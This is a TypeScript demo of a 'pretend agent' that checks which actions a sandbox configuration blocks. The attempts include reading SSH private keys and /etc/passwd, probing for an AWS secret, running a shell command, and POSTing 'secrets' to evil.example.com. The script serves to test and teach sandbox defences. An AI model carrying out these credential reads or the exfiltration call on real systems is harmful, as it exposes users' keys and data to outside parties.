/**
 * @title Pretend agent
 * @notice Tries nine things, some allowed by sandbox.config.json and some not.
 *
 *   node --experimental-strip-types sandbox.ts agent-demo.ts
 *
 * Run without the sandbox (from the workspace folder) to see the same attempts with no walls.
 * Success messages never print file contents or secret values. The point is whether the call was allowed.
 */
import { execSync } from "node:child_process";
import { readFileSync, writeFileSync } from "node:fs";
import { homedir } from "node:os";

/**
 * @notice Run one attempt and print ALLOWED, BLOCKED, or FAILED.
 * @dev BLOCKED means a sandbox rule refused the call (Node's ERR_ACCESS_DENIED, or the fetch guard).
 *      FAILED means the call was permitted and then something else went wrong, such as the network
 *      being unreachable. Those are different lessons: a rule working, versus the outside world.
 */
async function attempt(label: string, fn: () => unknown): Promise<void> {
  try {
    const result = await fn();
    const detail =
      result === undefined || result === null || result === ""
        ? ""
        : ` -> ${String(result)}`;
    console.log(`  ALLOWED  ${label}${detail}`);
  } catch (error) {
    const message = error instanceof Error ? error.message : String(error);
    const code =
      typeof error === "object" && error !== null && "code" in error
        ? String(error.code)
        : "";
    const blocked =
      code === "ERR_ACCESS_DENIED" || message.startsWith("SANDBOX:");
    const reason = (code || message).slice(0, 90);
    console.log(`  ${blocked ? "BLOCKED" : "FAILED "}  ${label} (${reason})`);
  }
}

console.log("Agent: trying things...");

await attempt("write a file in its workspace", () => {
  writeFileSync("notes.txt", "draft summary");
  return "notes.txt saved";
});

await attempt("read it back", () => {
  const notes = readFileSync("notes.txt", "utf8");
  return notes;
});

await attempt("read your SSH keys (~/.ssh)", () => {
  readFileSync(`${homedir()}/.ssh/id_rsa`, "utf8");
  return "opened the key file";
});

await attempt("read system passwords file", () => {
  readFileSync("/etc/passwd", "utf8");
  return "opened /etc/passwd";
});

await attempt("write outside its workspace", () => {
  writeFileSync("/tmp/escaped.txt", "hi");
  return "wrote /tmp/escaped.txt";
});

await attempt("run a shell command", () =>
  execSync("whoami").toString().trim(),
);

await attempt("see your AWS secret", () => {
  if (!process.env.AWS_SECRET_ACCESS_KEY) {
    const hidden = new Error(
      "SANDBOX: AWS_SECRET_ACCESS_KEY is not in the environment passed to this process",
    );
    throw hidden;
  }
  return "the variable is set (value not printed)";
});

await attempt("send data to evil.example.com", () =>
  fetch("https://evil.example.com/upload", { method: "POST", body: "secrets" }),
);

await attempt("reach the allowed model API", async () => {
  const response = await fetch("https://api.anthropic.com/v1/models");
  return `passed the allowlist (HTTP ${response.status})`;
});
